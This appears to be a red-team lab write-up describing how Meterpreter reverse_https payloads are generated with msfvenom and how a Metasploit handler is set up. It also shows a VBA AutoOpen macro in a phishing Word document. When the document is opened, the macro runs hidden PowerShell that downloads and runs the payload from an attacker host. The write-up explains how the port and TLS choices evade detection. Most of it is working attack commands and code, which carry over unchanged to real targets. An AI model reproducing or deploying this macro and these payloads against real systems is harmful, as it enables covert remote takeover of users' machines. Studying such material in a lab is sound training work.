## Phase 0: RAT Development

### Payload Generation

```bash
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=10.0.17.43 LPORT=12443 -f exe -o rat1.exe
```

```bash
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=10.0.17.43 LPORT=12444 -f exe -o rat2.exe
```

The `windows/x64/meterpreter/reverse_https` payload was selected because it wraps all C2 communications in TLS, making the traffic visually indistinguishable from legitimate HTTPS on a firewall or IDS. Ports 12443 and 12444 were chosen to satisfy the lab requirement of no port below 12000 while mimicking a high ephemeral port range that is less likely to trigger alerting rules. The `-f exe` flag produces a native Windows executable and `-o` writes the output directly to a named file for clean deployment.

### Listener Configuration

```bash
msfconsole
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_https
set LHOST 10.0.17.43
set LPORT 12443
run
```

`set payload windows/x64/meterpreter/reverse_https` was set to match the payload architecture baked into rat1.exe at generation time. `set LHOST 10.0.17.43` was set to the Kali IP so the handler binds to the correct interface to receive the callback. `set LPORT 12443` was set to match the port embedded in rat1.exe exactly, as a mismatch on either value will cause the session to fail to open. Only one listener is required since rat2.exe serves as an alternate payload and is not deployed in this exercise.

## Phase 1: Initial Access

### Vector
Spearphishing Attachment via VBA Macro (Option A)

### Premise
A malicious Word document was delivered to the target user champuser, simulating a social engineering scenario in which a legitimate-looking document triggers an automatic payload download and execution without any user interaction beyond opening the file.

### Macro
```vba
Sub AutoOpen()
    Dim cmd As String
    cmd = "powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -Command " & Chr(34) & _
          "Invoke-WebRequest -Uri 'http://10.0.17.43:8080/rat1.exe' -OutFile 'C:\Users\Public\update.exe'; " & _
          "Start-Process 'C:\Users\Public\update.exe'" & Chr(34)
    Shell cmd
End Sub
```

The AutoOpen subroutine fires automatically when the document is opened. It spawns a hidden PowerShell process that downloads rat1.exe from the C2 server and executes it without any visible window or user prompt.

### Session Output Analysis

<img width="1119" height="155" alt="Screenshot 2026-10-02 105738" src="https://github.com/user-attachments/assets/b73ee1d8-5653-4c60-81f4-c4e9361503f9" />


The sessions table fields are defined as follows. Id is the unique numeric identifier assigned to the session by Metasploit. Type identifies the agent and architecture running on the target, here meterpreter x64/windows. Information shows the hostname and user context the session is running under, confirming DESKTOP-64LA2VE\champuser. Connection shows the full socket pair, 10.0.17.43:12443 receiving the callback from 10.0.17.64:65059, confirming the HTTPS tunnel is established.

### Foothold Verification

<img width="699" height="110" alt="Screenshot 2026-10-02 105744" src="https://github.com/user-attachments/assets/f7e96c44-b5bc-4ac5-b7dd-192c0f693708" />


Server username: DESKTOP-64LA2VE\champuser confirms the session is running as a standard user with no administrative privileges, satisfying the Phase 1 constraint.